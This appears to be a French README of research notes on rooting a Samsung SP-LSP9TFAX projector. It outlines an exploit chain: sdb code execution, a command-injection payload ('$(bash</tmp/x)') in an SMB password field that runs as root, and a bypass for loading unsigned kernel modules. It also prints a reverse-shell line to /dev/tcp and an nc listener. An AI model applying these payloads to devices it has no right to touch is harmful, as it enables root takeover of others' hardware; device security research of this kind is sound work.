# SP-LSP9TFAX (KANTSU2) — root et outillage

Notes de terrain sur le **root du projecteur Samsung The Premiere SP-LSP9TFAX** et
les primitives obtenues une fois root (physmap RAM, modules noyau).

## Cible

- Modèle : Samsung The Premiere **SP-LSP9TFAX** (codename **KANTSU2**)
- SoC : **Novatek NT72671D** — noyau Linux **4.1.10** armv7, **Tizen 5.5**
- Firmware : **T-KSU2PDEUC-2743.0**
- IP (LAN domotique) : `192.168.10.242` — sdb sur le port **26101**
- Services : `avocd` (audio), `hdmicec-service`, `uilauncher`, `org.tizen.remotepc`…
- Règles maison : **RAM-only** (aucune écriture sur la flash du projecteur).

## Résumé de la chaîne

1. **Pied d'entrée** : `sdb` (proto Samsung) — l'injection `appinstall tpk` (outil
   `tvrun.py`) donne une exécution `uid=901 (sdk)` sur la TV.
2. **Root** via l'application **Remote PC** :
   - le client VNC Samsung se connecte à un **serveur VNC factice** (type de sécurité
     **AnonTLS**) sur la passerelle ;
   - le bouton **Shared Folder** déclenche un scan SMB puis un montage CIFS par
     `mount.smb.sh` (chemin `bash -c`) ;
   - le **mot de passe** du profil SMB contient le payload `$(bash</tmp/x)` (sans espace) :
     le `bash -c` du montage l'évalue en **root** → reverse shell root vers 4445.
3. **Après root** :
   - `/dev/sdp_mem` : lecture/écriture de la **RAM physique** (mmap, pgoff = PFN) ;
   - **bypass UEP** : `insmod` de modules noyau non signés (exec/mmap PROT_EXEC depuis
     `/tmp/ro`, bind ro de `/opt`) ;
   - compilation des modules sur la M7 (arbre noyau 4.1.10 Samsung).

## Documentation

- [docs/01-remote-pc-vnc-samba.md](docs/01-remote-pc-vnc-samba.md) — protocole VNC Samsung, serveur factice, injection Samba
- [docs/02-uep-bypass-modules.md](docs/02-uep-bypass-modules.md) — bypass UEP et chargement de modules noyau
- [docs/03-sdp_mem-physmap.md](docs/03-sdp_mem-physmap.md) — /dev/sdp_mem (RAM physique) et outils de dump
- [docs/04-recovery-apres-reboot.md](docs/04-recovery-apres-reboot.md) — refaire la chaîne après un reboot
- `tools/` — sources utiles (tvrun.py, helpers arm, dumper)

## Fichiers sur le projecteur (non persistants / temporaires)

- `/tmp/x` : script de connexion reverse (`bash -i >& /dev/tcp/192.168.10.4/4445 0>&1 &`)
- `/tmp/ro` : bind-mount en lecture seule de `/opt` (pour le bypass UEP)
- `/opt/` : nos binaires et modules (pgdump, pgsum, scanram, icallu.ko, opcfg.ko, …)
- `/opt/etc/ssl/certs/1e19e451.0` : CA ajoutée au magasin du projecteur pour le TLS du faux VNC
  (à supprimer après)

## État

- Root OK (shell root stable via `nc -lvnp 4445` en PTY, session persistante).
- Aucun état persistant modifié ; un reboot remet tout à zéro.
